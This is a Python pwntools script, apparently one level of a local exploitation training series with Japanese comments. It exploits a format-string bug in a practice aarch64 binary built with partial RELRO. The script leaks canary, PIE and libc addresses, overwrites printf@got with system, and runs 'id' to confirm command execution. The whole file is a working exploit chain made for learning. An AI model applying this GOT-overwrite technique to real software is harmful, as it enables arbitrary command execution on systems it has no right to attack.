"""部分 RELRO の printf@got を system に差し替える（Lv15）。"""

from .common import *  # noqa: F401,F403

def run_level15() -> bool:
    """部分 RELRO の GOT を書式文字列で書き換える。

    Full RELRO（Lv12 の題材）では GOT が読み取り専用になるので、書けるのはスタックの
    戻り先だけだった。`-Wl,-z,relro,-z,lazy` にすると GOT が書けるようになるので、
    `printf@got` を `system` に差し替えてしまえる。次の `printf(buf)` が `system(buf)`
    になって、入力がそのままコマンドとして走る。

    リークは3つ。%41$p が canary、%43$p が main+0xc（PIE）、%45$p が libc の戻り先。
    """
    elf = ELF("./hello_aarch64_fmt_lazy", checksec=False)
    libc = ELF(LIBC_PATH, checksec=False)
    LIBC_OFF = 0x22f1c        # %45$p の値の libc 先頭からのオフセット（実測）

    for attempt in range(1, 31):
        io = process("./hello_aarch64_fmt_lazy")
        io.sendline(b"%41$p.%43$p.%45$p")
        line = io.recvline(timeout=3).decode(errors="replace").strip()
        try:
            canary_v, ret_v, libc_v = (int(x, 16) for x in line.split("."))
        except ValueError:
            io.close()
            continue

        pie = pie_from_ret(elf, ret_v)
        libc_base = libc_v - LIBC_OFF
        if pie & 0xFFF or libc_base & 0xFFF or not pie or not libc_base:
            io.close()
            continue

        got = pie + elf.got["printf"]
        system = libc_base + libc.symbols["system"]
        # 上位 2 バイトは 0 のままなので 3 ハーフ。ポインタは buf+64（17 番目以降の引数）。
        payload = fmtpayload.build_payload(
            system, [got + 2 * i for i in range(3)],
            first_index=17, ptr_offset=64, terminate=True)
        if len(payload) > 256 or not clean(payload):
            io.close()
            continue

        log.success(f"pie={pie:#x} libc={libc_base:#x} printf@got={got:#x} system={system:#x} (attempt {attempt})")
        io.sendline(payload)
        io.recvline(timeout=3)              # 書き込みの echo
        io.sendline(b"id")                  # scanf("%s") なので空白なしの1語
        out = io.recvall(timeout=4).decode(errors="replace")
        print(out[-200:])
        # コマンドは printf(buf) 経由で走るので、echo ではなく id の出力で判定する
        return "uid=" in out
    return False


def run() -> bool:
    return run_level15()
